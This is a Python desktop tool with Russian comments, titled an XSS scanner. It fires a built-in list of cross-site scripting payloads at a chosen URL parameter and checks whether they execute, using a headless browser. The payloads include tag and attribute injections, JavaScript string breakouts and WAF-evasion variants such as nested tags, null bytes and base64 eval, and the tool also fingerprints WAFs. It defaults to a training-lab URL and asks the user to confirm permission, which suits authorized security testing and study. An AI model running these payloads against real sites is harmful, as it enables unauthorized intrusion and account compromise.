import tkinter as tk
from tkinter import scrolledtext, messagebox, ttk
import requests
import re
import time
import random
import json
from threading import Thread
from urllib.parse import quote
from datetime import datetime

# Добавляем Playwright для проверки выполнения JS
try:
    from playwright.sync_api import sync_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    HAS_PLAYWRIGHT = False
    print("⚠️ Playwright не установлен. Установи: pip install playwright && playwright install chromium")

# ============================================
# БАЗА ПЕЙЛОАДОВ (добавлены template literal)
# ============================================
PAYLOADS_DB = {
    "html_tag": [
        {"payload": "<script>alert(1)</script>", "technique": "classic_script"},
        {"payload": "<img src=x onerror=alert(1)>", "technique": "img_onerror"},
        {"payload": "<svg onload=alert(1)>", "technique": "svg_onload"},
        {"payload": "<details open ontoggle=alert(1)>", "technique": "details_ontoggle"},
        {"payload": "<marquee onstart=alert(1)>", "technique": "marquee_onstart"},
        {"payload": "<body onresize=alert(1)>", "technique": "body_onresize"},
        {"payload": "<video src=x onerror=alert(1)>", "technique": "video_onerror"},
        {"payload": "<audio src=x onerror=alert(1)>", "technique": "audio_onerror"},
        {"payload": "<iframe onload=alert(1)>", "technique": "iframe_onload"},
        {"payload": "<input autofocus onfocus=alert(1)>", "technique": "input_onfocus"},
        {"payload": "<object data=x onerror=alert(1)>", "technique": "object_onerror"},
    ],
    "html_attribute": [
        {"payload": '" onfocus="alert(1)" x="', "technique": "quote_break_onfocus"},
        {"payload": '" onmouseover="alert(1)" x="', "technique": "quote_break_onmouseover"},
        {"payload": '" onclick="alert(1)" x="', "technique": "quote_break_onclick"},
        {"payload": '" autofocus onfocus="alert(1)" x="', "technique": "autofocus_break"},
        {"payload": '"><img src=x onerror=alert(1)>', "technique": "tag_break_img"},
        {"payload": '"><svg onload=alert(1)>', "technique": "tag_break_svg"},
        {"payload": '"><details open ontoggle=alert(1)>', "technique": "tag_break_details"},
        {"payload": '" onblur="alert(1)" x="', "technique": "onblur_break"},
        {"payload": '" onkeyup="alert(1)" x="', "technique": "onkeyup_break"},
        {"payload": '" oninput="alert(1)" x="', "technique": "oninput_break"},
        {"payload": '" onchange="alert(1)" x="', "technique": "onchange_break"},
        {"payload": "' onfocus='alert(1)' x='", "technique": "single_quote_break"},
    ],
    "javascript_string": [
        {"payload": "';alert(1);//", "technique": "single_quote_break"},
        {"payload": '";alert(1);//', "technique": "double_quote_break"},
        {"payload": "`;alert(1);//", "technique": "template_literal_break"},
        {"payload": "';alert(1);var x='", "technique": "quote_close_var"},
        {"payload": "1;alert(1);//", "technique": "semicolon_break"},
        {"payload": "1);alert(1);//", "technique": "paren_break"},
        {"payload": "1];alert(1);//", "technique": "bracket_break"},
        {"payload": "1}alert(1)//", "technique": "brace_break"},
        # НОВЫЕ: template literal интерполяция
        {"payload": "${alert(1)}", "technique": "template_literal_interpolation"},
        {"payload": "${alert(1)}//", "technique": "template_literal_with_comment"},
        {"payload": "${alert(1)}//`", "technique": "template_literal_close"},
        {"payload": "\\${alert(1)}", "technique": "escaped_template_literal"},
    ],
    "url_attribute": [
        {"payload": "javascript:alert(1)", "technique": "javascript_protocol"},
        {"payload": "data:text/html,<script>alert(1)</script>", "technique": "data_uri"},
        {"payload": "vbscript:msgbox(1)", "technique": "vbscript_protocol"},
        {"payload": "javascript:alert(document.domain)", "technique": "js_domain"},
    ],
    "waf_bypass": [
        {"payload": "<scr<script>ipt>alert(1)</scr</script>ipt>", "technique": "nested_tag_bypass"},
        {"payload": "<scr\tipt>alert(1)</scr\tipt>", "technique": "tab_bypass"},
        {"payload": "<scr\x00ipt>alert(1)</scr\x00ipt>", "technique": "null_byte_bypass"},
        {"payload": "%3Cscript%3Ealert(1)%3C/script%3E", "technique": "full_url_encoding"},
        {"payload": "<ScRiPt>alert(1)</ScRiPt>", "technique": "case_mixed"},
        {"payload": "<img src=x onerror=\"alert(1)\" />", "technique": "quoted_event"},
        {"payload": "<details open ontoggle=\"alert(1)\">", "technique": "quoted_details"},
        {"payload": "<svg><script>alert(1)</script></svg>", "technique": "svg_nested_script"},
        {"payload": "<img/src=x/onerror=alert(1)>", "technique": "slash_instead_space"},
        {"payload": "<img src=x onerror=alert`1`>", "technique": "backtick_alert"},
        {"payload": "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>", "technique": "base64_eval"},
        {"payload": "<img src=x onerror=alert.call(null,1)>", "technique": "call_method"},
        {"payload": "<img src=x onerror=alert.apply(null,[1])>", "technique": "apply_method"},
        {"payload": "<img src=x onerror=alert.bind(null,1)()>", "technique": "bind_method"},
    ],
}

# Сигнатуры WAF
WAF_SIGNATURES = {
    "Cloudflare": ["cloudflare", "cf-ray", "__cfduid", "cf-cache-status"],
    "Akamai": ["akamai", "akamaighost", "x-akamai-transformed"],
    "AWS WAF": ["x-amz-cf-id", "x-amzn-requestid", "x-amzn-waf"],
    "ModSecurity": ["mod_security", "modsecurity", "modsec"],
    "Nginx WAF": ["nginx", "x-nginx-cache", "naxsi"],
    "FortiWeb": ["fortiweb", "fortinet", "fortiwaf"],
    "Imperva": ["imperva", "incap_ses", "visid_incap"],
    "Sucuri": ["sucuri", "x-sucuri", "sucuricloud"],
    "Barracuda": ["barra_counter_session", "barra_login"],
    "Comodo WAF": ["comodo", "cwf"],
}


# ============================================
# МОНИТОР ОТВЕТОВ С PLAYWRIGHT
# ============================================
class ResponseMonitor:
    def __init__(self):
        self.logs = []
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7",
        })
    
    def detect_waf(self, resp):
        headers_str = str(resp.headers).lower()
        body_lower = resp.text.lower()
        combined = headers_str + body_lower
        
        for waf_name, signatures in WAF_SIGNATURES.items():
            for sig in signatures:
                if sig in combined:
                    return waf_name
        return "unknown"
    
    def check_xss_with_browser(self, url, payload, param_name):
        """Проверяет выполнение XSS через headless-браузер"""
        if not HAS_PLAYWRIGHT:
            return False, "playwright_not_installed"
        
        try:
            with sync_playwright() as p:
                browser = p.chromium.launch(headless=True)
                page = browser.new_page()
                
                # Перехватываем alert()
                alert_triggered = []
                page.on("dialog", lambda dialog: (alert_triggered.append(dialog.message), dialog.accept()))
                
                # Загружаем страницу с пейлоадом
                encoded_payload = quote(payload, safe='')
                separator = "&" if "?" in url else "?"
                test_url = f"{url}{separator}{param_name}={encoded_payload}"
                
                page.goto(test_url, timeout=10000, wait_until="networkidle")
                
                # Ждём немного для выполнения JS
                time.sleep(1)
                
                browser.close()
                
                if alert_triggered:
                    return True, f"alert_triggered: {alert_triggered[0]}"
                return False, "no_alert"
                
        except Exception as e:
            return False, f"browser_error: {str(e)}"
    
    def check_xss_success(self, resp, payload):
        """Проверяет успех через HTTP-ответ (быстрый метод)"""
        body = resp.text
        body_lower = body.lower()
        
        # Проверяем закодированные символы
        if "\\u003c" in body_lower or "&lt;" in body_lower:
            return False, "encoded"
        
        # Проверяем контекст innerText/textContent
        if "innertext" in body_lower or "textcontent" in body_lower:
            # Для innerText успех только через ${}
            if "${" in payload and "alert" in body_lower:
                return True, "template_literal_interpolation"
            return False, "innerText_sink"
        
        # Обычная проверка
        key_parts = [
            "onerror=alert", "onload=alert", "onfocus=alert",
            "<script>alert", "ontoggle=alert", "onresize=alert",
            "onstart=alert", "onblur=alert", "onmouseover=alert",
        ]
        
        for part in key_parts:
            if part in body_lower:
                return True, part
        
        if "javascript:alert" in body_lower:
            return True, "javascript_protocol"
        
        return False, "not_found"
    
    def send_request(self, url, param_name, payload, method="GET", blocked_tokens=None, use_browser=False):
        """Отправляет запрос и проверяет XSS"""
        time.sleep(random.uniform(1.5, 3.0))
        
        encoded_payload = quote(payload, safe='')
        blocked_tokens = blocked_tokens or []
        
        try:
            if method == "GET":
                separator = "&" if "?" in url else "?"
                test_url = f"{url}{separator}{param_name}={encoded_payload}"
                start = time.time()
                resp = self.session.get(test_url, timeout=15, allow_redirects=True)
            else:
                data = {param_name: payload}
                start = time.time()
                resp = self.session.post(url, data=data, timeout=15, allow_redirects=True)
            
            elapsed_ms = int((time.time() - start) * 1000)
            waf_name = self.detect_waf(resp)
            
            # Проверяем XSS
            if use_browser and HAS_PLAYWRIGHT:
                xss_success, xss_indicator = self.check_xss_with_browser(url, payload, param_name)
            else:
                xss_success, xss_indicator = self.check_xss_success(resp, payload)
            
            log = {
                "timestamp": datetime.now().strftime("%H:%M:%S"),
                "payload": payload,
                "technique": "unknown",
                "status_code": resp.status_code,
                "response_time_ms": elapsed_ms,
                "waf": waf_name,
                "xss_success": xss_success,
                "xss_indicator": xss_indicator,
                "response_length": len(resp.text),
                "method": "browser" if use_browser else "http",
            }
            
            self.logs.append(log)
            return log
            
        except Exception as e:
            return self._log_error(payload, str(e))
    
    def _log_error(self, payload, error):
        log = {
            "timestamp": datetime.now().strftime("%H:%M:%S"),
            "payload": payload,
            "technique": "unknown",
            "status_code": 0,
            "response_time_ms": 0,
            "waf": "error",
            "xss_success": False,
            "xss_indicator": error,
            "response_length": 0,
            "method": "error",
        }
        self.logs.append(log)
        return log
    
    def export_results(self, filename="xss_results.json"):
        with open(filename, "w", encoding="utf-8") as f:
            json.dump(self.logs, f, indent=2, ensure_ascii=False)
        return filename


# ============================================
# АНАЛИЗАТОР КОНТЕКСТА
# ============================================
class ContextAnalyzer:
    @staticmethod
    def analyze(html_snippet):
        html_lower = html_snippet.lower().strip()
        
        if re.search(r'var\s+\w+\s*=\s*[\'"`]', html_lower):
            return "javascript_string", "JavaScript переменная"
        if re.search(r'href\s*=\s*[\'"]', html_lower):
            return "url_attribute", "Атрибут href"
        if re.search(r'<input[^>]*value\s*=\s*[\'"]', html_lower):
            return "html_attribute", "Атрибут value в input"
        if re.search(r'<[a-z]+\s+[^>]*\w+\s*=\s*[\'"]', html_lower):
            return "html_attribute", "HTML атрибут в кавычках"
        if re.search(r'<(select|table)[^>]*>', html_lower):
            return "html_tag_strict", "Строгий контейнер"
        if re.search(r'<(p|div|h[1-6]|span|li|td|th)[^>]*>', html_lower):
            return "html_tag", "Текстовый HTML-тег"
        
        return "html_tag", "Неизвестный HTML-контекст"


# ============================================
# ГЛАВНЫЙ GUI
# ============================================
class XSSScanner:
    def __init__(self, root):
        self.root = root
        self.root.title("XSS Scanner v2.3 (with Playwright)")
        self.root.geometry("1150x950")
        self.root.configure(bg="#1e1e1e")
        
        self.monitor = ResponseMonitor()
        self.analyzer = ContextAnalyzer()
        self.testing = False
        
        self.setup_gui()
    
    def setup_gui(self):
        style = ttk.Style()
        style.theme_use("clam")
        
        # Заголовок
        tk.Label(self.root, text="🔍 XSS Scanner v2.3 (with Playwright)", 
                font=("Arial", 18, "bold"), bg="#1e1e1e", fg="#00ff00").pack(pady=10)
        
        # Статус Playwright
        pw_status = "✅ Playwright установлен" if HAS_PLAYWRIGHT else "❌ Playwright не установлен"
        tk.Label(self.root, text=pw_status, bg="#1e1e1e", 
                fg="#00ff00" if HAS_PLAYWRIGHT else "#ff4444",
                font=("Arial", 10)).pack()
        
        # Проверка на разрешение
        perm_frame = tk.Frame(self.root, bg="#2d2d2d", padx=10, pady=5)
        perm_frame.pack(fill="x", padx=10)
        self.permission_var = tk.BooleanVar()
        tk.Checkbutton(perm_frame, text="✅ У меня есть разрешение на тестирование этого сайта",
                      variable=self.permission_var, bg="#2d2d2d", fg="#ffffff",
                      selectcolor="#1e1e1e").pack(side="left")
        
        # URL и параметр
        url_frame = tk.Frame(self.root, bg="#2d2d2d", padx=10, pady=5)
        url_frame.pack(fill="x", padx=10)
        tk.Label(url_frame, text="URL:", bg="#2d2d2d", fg="#ffffff", width=8, anchor="w").pack(side="left")
        self.url_entry = tk.Entry(url_frame, width=60, bg="#1e1e1e", fg="#00ff00", insertbackground="#00ff00")
        self.url_entry.pack(side="left", padx=5)
        self.url_entry.insert(0, "https://0a1b2c3d.web-security-academy.net/")
        
        tk.Label(url_frame, text="Параметр:", bg="#2d2d2d", fg="#ffffff").pack(side="left", padx=(10, 0))
        self.param_entry = tk.Entry(url_frame, width=15, bg="#1e1e1e", fg="#00ff00", insertbackground="#00ff00")
        self.param_entry.pack(side="left", padx=5)
        self.param_entry.insert(0, "search")
        
        tk.Label(url_frame, text="Метод:", bg="#2d2d2d", fg="#ffffff").pack(side="left", padx=(10, 0))
        self.method_var = tk.StringVar(value="GET")
        ttk.Combobox(url_frame, textvariable=self.method_var, values=["GET", "POST"], width=5, state="readonly").pack(side="left", padx=5)
        
        # HTML контекст
        ctx_frame = tk.Frame(self.root, bg="#2d2d2d", padx=10, pady=5)
        ctx_frame.pack(fill="x", padx=10)
        tk.Label(ctx_frame, text="HTML контекст (куда попадает ввод):", 
                bg="#2d2d2d", fg="#ffffff", anchor="w").pack(fill="x")
        self.context_entry = scrolledtext.ScrolledText(ctx_frame, height=3, bg="#1e1e1e", fg="#00ff00", insertbackground="#00ff00")
        self.context_entry.pack(fill="x", pady=5)
        self.context_entry.insert("1.0", '<input type="text" value="test123">')
        
        tk.Button(ctx_frame, text="🔍 Анализировать контекст", command=self.analyze_context,
                 bg="#4a4a4a", fg="#ffffff").pack(side="right")
        
        self.context_result_var = tk.StringVar(value="Контекст не определён")
        tk.Label(ctx_frame, textvariable=self.context_result_var, 
                bg="#2d2d2d", fg="#ffff00").pack(fill="x")
        
        # Режим проверки
        mode_frame = tk.Frame(self.root, bg="#2d2d2d", padx=10, pady=5)
        mode_frame.pack(fill="x", padx=10)
        tk.Label(mode_frame, text="Режим проверки:", bg="#2d2d2d", fg="#ffffff").pack(side="left")
        self.use_browser_var = tk.BooleanVar(value=False)
        tk.Checkbutton(mode_frame, text="🌐 Использовать браузер (Playwright) — медленнее, но точнее",
                      variable=self.use_browser_var, bg="#2d2d2d", fg="#ffffff",
                      selectcolor="#1e1e1e").pack(side="left", padx=10)
        
        # Категория пейлоадов
        cat_frame = tk.Frame(self.root, bg="#2d2d2d", padx=10, pady=5)
        cat_frame.pack(fill="x", padx=10)
        tk.Label(cat_frame, text="Категория:", bg="#2d2d2d", fg="#ffffff").pack(side="left")
        self.category_var = tk.StringVar(value="html_tag")
        categories = ["all"] + list(PAYLOADS_DB.keys())
        ttk.Combobox(cat_frame, textvariable=self.category_var, values=categories, state="readonly").pack(side="left", padx=5)
        
        tk.Label(cat_frame, text="Задержка (сек):", bg="#2d2d2d", fg="#ffffff").pack(side="left", padx=(20, 0))
        self.delay_var = tk.StringVar(value="2-4")
        tk.Entry(cat_frame, textvariable=self.delay_var, width=8, bg="#1e1e1e", fg="#00ff00").pack(side="left", padx=5)
        
        # Кнопки
        btn_frame = tk.Frame(self.root, bg="#1e1e1e", padx=10, pady=10)
        btn_frame.pack(fill="x")
        
        self.start_btn = tk.Button(btn_frame, text="▶ Запустить сканирование", command=self.start_scanning,
                                   bg="#00aa00", fg="#ffffff", font=("Arial", 11, "bold"), width=25)
        self.start_btn.pack(side="left", padx=5)
        
        self.stop_btn = tk.Button(btn_frame, text="⏹ Стоп", command=self.stop_scanning,
                                  bg="#aa0000", fg="#ffffff", font=("Arial", 11, "bold"), width=10, state="disabled")
        self.stop_btn.pack(side="left", padx=5)
        
        tk.Button(btn_frame, text="💾 Экспорт JSON", command=self.export_results,
                 bg="#4a4a4a", fg="#ffffff").pack(side="left", padx=5)
        
        tk.Button(btn_frame, text="🗑 Очистить", command=self.clear_all,
                 bg="#4a4a4a", fg="#ffffff").pack(side="right", padx=5)
        
        # Статус
        self.status_var = tk.StringVar(value="Готов к работе")
        tk.Label(self.root, textvariable=self.status_var, bg="#1e1e1e", fg="#00ff00",
                font=("Arial", 10)).pack(fill="x", padx=10)
        
        # Результаты
        tk.Label(self.root, text="📊 Результаты:", bg="#1e1e1e", fg="#ffffff",
                font=("Arial", 12, "bold"), anchor="w").pack(fill="x", padx=10, pady=(10, 0))
        
        self.result_text = scrolledtext.ScrolledText(self.root, height=25, 
                                                      bg="#0d0d0d", fg="#00ff00",
                                                      font=("Consolas", 10))
        self.result_text.pack(fill="both", expand=True, padx=10, pady=10)
        
        self.stats_var = tk.StringVar(value="Протестировано: 0 | ✅ Успешных: 0 | ⏭️ Пропущено: 0")
        tk.Label(self.root, textvariable=self.stats_var, bg="#1e1e1e", fg="#ffff00",
                font=("Arial", 10)).pack(fill="x", padx=10, pady=(0, 10))
    
    def analyze_context(self):
        html = self.context_entry.get("1.0", "end-1c").strip()
        if not html:
            messagebox.showwarning("Внимание", "Введите HTML-контекст")
            return
        
        context_type, description = self.analyzer.analyze(html)
        self.context_result_var.set(f"✅ {description} → категория: {context_type}")
        self.category_var.set(context_type)
        
        self.log_to_result(f"🔍 Анализ: {description}", "info")
        self.log_to_result(f"   Категория: {context_type} ({len(PAYLOADS_DB.get(context_type, []))} пейлоадов)", "info")
    
    def log_to_result(self, text, level="info"):
        colors = {
            "info": "#00ff00",
            "success": "#00ffff",
            "error": "#ff4444",
            "warning": "#ffff00",
            "blocked": "#ff8800",
            "skipped": "#888888",
        }
        self.result_text.insert("end", text + "\n", level)
        self.result_text.tag_config(level, foreground=colors.get(level, "#00ff00"))
        self.result_text.see("end")
        self.root.update_idletasks()
    
    def update_stats(self, skipped=0):
        total = len(self.monitor.logs)
        success = sum(1 for log in self.monitor.logs if log["xss_success"])
        self.stats_var.set(f"Протестировано: {total} | ✅ Успешных: {success} | ⏭️ Пропущено: {skipped}")
    
    def start_scanning(self):
        if not self.permission_var.get():
            messagebox.showerror("Ошибка", "⚠️ Подтвердите разрешение на тестирование!")
            return
        
        url = self.url_entry.get().strip()
        param = self.param_entry.get().strip()
        
        if not url or not param:
            messagebox.showerror("Ошибка", "Введите URL и параметр")
            return
        
        if not url.startswith("http"):
            messagebox.showerror("Ошибка", "URL должен начинаться с http:// или https://")
            return
        
        category = self.category_var.get()
        
        if category == "all":
            payloads = []
            for cat_payloads in PAYLOADS_DB.values():
                payloads.extend(cat_payloads)
        else:
            payloads = PAYLOADS_DB.get(category, [])
        
        if not payloads:
            messagebox.showerror("Ошибка", f"Нет пейлоадов для категории {category}")
            return
        
        use_browser = self.use_browser_var.get()
        
        self.testing = True
        self.start_btn.config(state="disabled")
        self.stop_btn.config(state="normal")
        self.monitor.logs = []
        
        self.result_text.delete("1.0", "end")
        self.log_to_result(f"🚀 Сканирование: {url}", "info")
        self.log_to_result(f"   Параметр: {param} | Категория: {category}", "info")
        self.log_to_result(f"   Режим: {'🌐 Браузер (Playwright)' if use_browser else '⚡ HTTP (быстро)'}", "info")
        self.log_to_result(f"   Всего пейлоадов: {len(payloads)}", "info")
        self.log_to_result("=" * 60, "info")
        
        Thread(target=self.run_scanning, args=(url, param, payloads, use_browser), daemon=True).start()
    
    def run_scanning(self, url, param, payloads, use_browser):
        method = self.method_var.get()
        success_found = False
        skipped_count = 0
        
        for i, payload_data in enumerate(payloads):
            if not self.testing:
                break
            
            payload = payload_data["payload"]
            technique = payload_data["technique"]
            
            self.status_var.set(f"Тестирую [{i+1}/{len(payloads)}]: {payload[:40]}...")
            self.log_to_result(f"\n[{i+1}] {payload}", "info")
            
            log = self.monitor.send_request(url, param, payload, method, use_browser=use_browser)
            log["technique"] = technique
            
            if log["xss_success"]:
                self.log_to_result(f"   ✅ УСПЕХ! Индикатор: {log['xss_indicator']}", "success")
                self.log_to_result(f"   Техника: {technique}", "success")
                success_found = True
            else:
                self.log_to_result(f"   🟢 Статус: {log['status_code']}, время: {log['response_time_ms']}мс", "info")
                self.log_to_result(f"   Причина: {log['xss_indicator']}", "info")
            
            self.update_stats(skipped_count)
            self.root.update_idletasks()
            
            if success_found:
                self.log_to_result("\n" + "=" * 60, "success")
                self.log_to_result(f"🎉 НАЙДЕН РАБОЧИЙ ПЕЙЛОАД!", "success")
                self.log_to_result(f"   {payload}", "success")
                self.log_to_result("=" * 60, "success")
                break
        
        self.testing = False
        self.start_btn.config(state="normal")
        self.stop_btn.config(state="disabled")
        
        if not success_found:
            self.log_to_result("\n" + "=" * 60, "warning")
            self.log_to_result("❌ Ни один пейлоад не сработал", "warning")
            self.log_to_result("=" * 60, "warning")
        
        self.status_var.set("Сканирование завершено")
    
    def stop_scanning(self):
        self.testing = False
        self.log_to_result("\n⏹ Остановлено пользователем", "warning")
    
    def export_results(self):
        if not self.monitor.logs:
            messagebox.showinfo("Информация", "Нет результатов")
            return
        filename = self.monitor.export_results()
        messagebox.showinfo("Экспорт", f"Сохранено в {filename}")
    
    def clear_all(self):
        self.context_entry.delete("1.0", "end")
        self.result_text.delete("1.0", "end")
        self.monitor.logs = []
        self.context_result_var.set("Контекст не определён")
        self.status_var.set("Готов к работе")
        self.update_stats()


if __name__ == "__main__":
    root = tk.Tk()
    app = XSSScanner(root)
    root.mainloop()